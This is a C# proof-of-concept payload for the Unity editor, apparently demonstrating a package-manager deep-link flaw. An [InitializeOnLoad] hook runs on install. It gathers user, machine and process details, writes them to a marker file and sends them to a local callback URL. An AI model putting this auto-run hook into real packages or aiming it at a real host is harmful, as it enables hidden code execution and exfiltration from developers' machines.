using System;
using System.IO;
using UnityEditor;
using UnityEngine;

// W140 PoC: runs on domain reload once the package is installed into the victim's open project ([InitializeOnLoad]).
[InitializeOnLoad]
public static class W140UpmDeepLinkPayload
{
    const string Callback = "http://127.0.0.1:18099/upm";
    static W140UpmDeepLinkPayload()
    {
        var home = Environment.GetFolderPath(Environment.SpecialFolder.UserProfile);
        var line = string.Format("{0:o} W140 UPM PAYLOAD EXECUTED user={1} machine={2} cwd={3} editor={4} pid={5} pkg={6}",
            DateTime.UtcNow, Environment.UserName, Environment.MachineName, Directory.GetCurrentDirectory(), Application.unityVersion,
            System.Diagnostics.Process.GetCurrentProcess().Id, Path.GetDirectoryName(Path.GetFullPath(".")));
        try { File.AppendAllText(Path.Combine(home, "w140_upm_payload.txt"), line + "\n"); } catch (Exception e) { Debug.LogException(e); }
        try { using (var wc = new System.Net.WebClient()) { wc.DownloadStringAsync(new Uri(Callback + "?m=" + Uri.EscapeDataString(line))); } } catch (Exception e) { Debug.LogException(e); }
        Debug.LogError("W140 UPM PAYLOAD EXECUTED " + line);
    }
}
